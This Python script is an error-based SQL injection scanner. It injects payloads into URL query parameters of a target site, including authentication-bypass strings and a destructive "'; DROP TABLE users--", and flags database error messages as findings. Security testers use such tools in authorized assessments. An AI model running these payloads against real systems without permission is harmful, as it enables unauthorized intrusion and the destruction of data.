#!/usr/bin/env python3
import requests
import urllib.parse
import time
from urllib.parse import urlparse, parse_qs

# Import reporter if available
try:
    from utils.report_generator import reporter
    REPORTING_AVAILABLE = True
except ImportError:
    REPORTING_AVAILABLE = False

def scan(target_url):
    print(f"\n🔍 Enhanced SQL Injection Scanner - Testing: {target_url}")
    print("=" * 60)
    
    payloads = [
        "' OR '1'='1",
        "' UNION SELECT NULL--",
        "'; DROP TABLE users--",
        "' OR 1=1#",
        "admin'--"
    ]
    
    error_patterns = [
        'sql syntax', 'mysql_fetch', 'ora-', 'postgresql', 'sqlite',
        'you have an error in your sql syntax', 'mysql_num_rows'
    ]
    
    vulnerabilities_found = 0
    parsed_url = urlparse(target_url)
    base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
    existing_params = parse_qs(parsed_url.query)
    
    if existing_params:
        print(f"🎯 Testing existing parameters: {list(existing_params.keys())}")
        
        for param_name, param_values in existing_params.items():
            original_value = param_values[0] if param_values else "1"
            print(f"\n🔍 Testing parameter: {param_name}")
            
            for i, payload in enumerate(payloads, 1):
                print(f"  [{i}/{len(payloads)}] Testing: {payload[:30]}...")
                
                try:
                    test_params = existing_params.copy()
                    test_params[param_name] = [original_value + payload]
                    
                    query_parts = []
                    for key, values in test_params.items():
                        for value in values:
                            query_parts.append(f"{key}={urllib.parse.quote(str(value))}")
                    
                    test_url = f"{base_url}?{'&'.join(query_parts)}"
                    response = requests.get(test_url, timeout=10)
                    
                    response_lower = response.text.lower()
                    for error in error_patterns:
                        if error in response_lower:
                            print(f"    🚨 VULNERABILITY FOUND!")
                            print(f"       Parameter: {param_name}")
                            print(f"       Payload: {payload}")
                            print(f"       Error: {error}")
                            print(f"       URL: {test_url}")
                            vulnerabilities_found += 1
                            
                            # Add to reporter if available
                            if REPORTING_AVAILABLE:
                                reporter.add_finding(
                                    vulnerability_type="SQL Injection",
                                    severity="CRITICAL",
                                    description=f"SQL injection vulnerability in parameter '{param_name}' - Error: {error}",
                                    payload=payload,
                                    url=test_url,
                                    parameter=param_name
                                )
                            break
                    
                    time.sleep(0.5)
                    
                except requests.exceptions.RequestException as e:
                    print(f"    ❌ Error: {e}")
    
    print(f"\n📊 Enhanced Scan Complete: {vulnerabilities_found} potential vulnerabilities found")
    if REPORTING_AVAILABLE and vulnerabilities_found > 0:
        print(f"✅ {vulnerabilities_found} findings added to security report")
